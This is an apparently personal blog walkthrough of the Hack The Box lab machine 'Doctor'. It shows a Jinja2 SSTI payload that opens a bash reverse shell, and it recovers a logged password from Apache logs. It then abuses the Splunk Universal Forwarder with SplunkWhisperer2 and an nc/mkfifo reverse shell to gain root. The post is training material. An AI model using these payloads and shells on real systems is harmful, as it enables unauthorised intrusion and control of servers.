---
title: "Hackthebox Doctor Walkthrough"
description: "Hackthebox Doctor Walkthrough"
date: 2026-12-17 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Doctor,Walkthrough,Linux]
image :
    path : /assets/img/doctor/banner.png
---

- Doctor is a Linux Easy Level Machine . i find a doctors.htb vhost running a flask blog that is vulnerable to server side template injection in the message title , use it for a reverse shell as web , recover shaun's password from a reset attempt logged in apache , and finally abuse a Splunk Universal Forwarder on port 8089 to run code as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . the web page mentioned a doctors.htb domain so i added it to my hosts file .

![](/assets/img/doctor/20260624204225.png)

![](/assets/img/doctor/20260624204325.png)

- fuzzing vhosts gave me a www entry , and the doctor secure messaging portal let me register and log in .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/doctor]
└─$ ffuf -u "http://doctors.htb" -H "Host: FUZZ.doctors.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 19848
www                     [Status: 302, Size: 237]
```

![](/assets/img/doctor/20260624204741.png)

![](/assets/img/doctor/20260624205046.png)

- looking at the page source i noticed an archive link still under beta . the new message form stores a title , and the source showed the field reflecting back so i tested it for template injection .

```
              <!--archive still under beta testing<a class="nav-item nav-link" href="/archive">Archive</a>-->
```

![](/assets/img/doctor/20260624212440.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the title field is vulnerable to SSTI . i put a jinja2 payload in it , then visited /archive to trigger the render and caught a reverse shell as web .

```
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("bash -c 'bash -i >& /dev/tcp/10.10.16.93/1234 0>&1'").read()}}{%endif%}{%endfor%}
```

![](/assets/img/doctor/20260624213207.png)

```
web@doctor:~$ whoami
web
web@doctor:~$ id
uid=1001(web) gid=1001(web) groups=1001(web),4(adm)
```

- i am in the adm group , which can read logs . grepping apache logs for password turned up a failed reset where shaun typed his password into the email field .

```
web@doctor:/tmp$ grep -R -e 'password' /var/log/
/var/log/apache2/backup:10.10.14.4 - - [05/Sep/2020:11:17:34 +2000] "POST /reset_password?email=Guitar123" 500 453 "http://doctor.htb/reset_password"
```

- that password worked for shaun , and i read the user flag .

```
web@doctor:~$ su shaun
Password: Guitar123
shaun@doctor:/home/web$ cat ~/user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- enumeration showed a Splunk forwarder management service on port 8089 . the Universal Forwarder accepts remote commands and does not validate the sender , so i used SplunkWhisperer2 with shaun's creds to run a reverse shell as root .

```
┌──(kali㉿kali)-[~/…/SplunkWhisperer2/PySplunkWhisperer2]
└─$ python3 PySplunkWhisperer2_remote.py --host 10.129.2.21 --lhost 10.10.16.93 --username shaun --password Guitar123 --payload 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.16.93 4444 >/tmp/f'
[+] Authenticated
[+] App installed, your code should be running now!
```

```
root@doctor:/# cat /root/root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
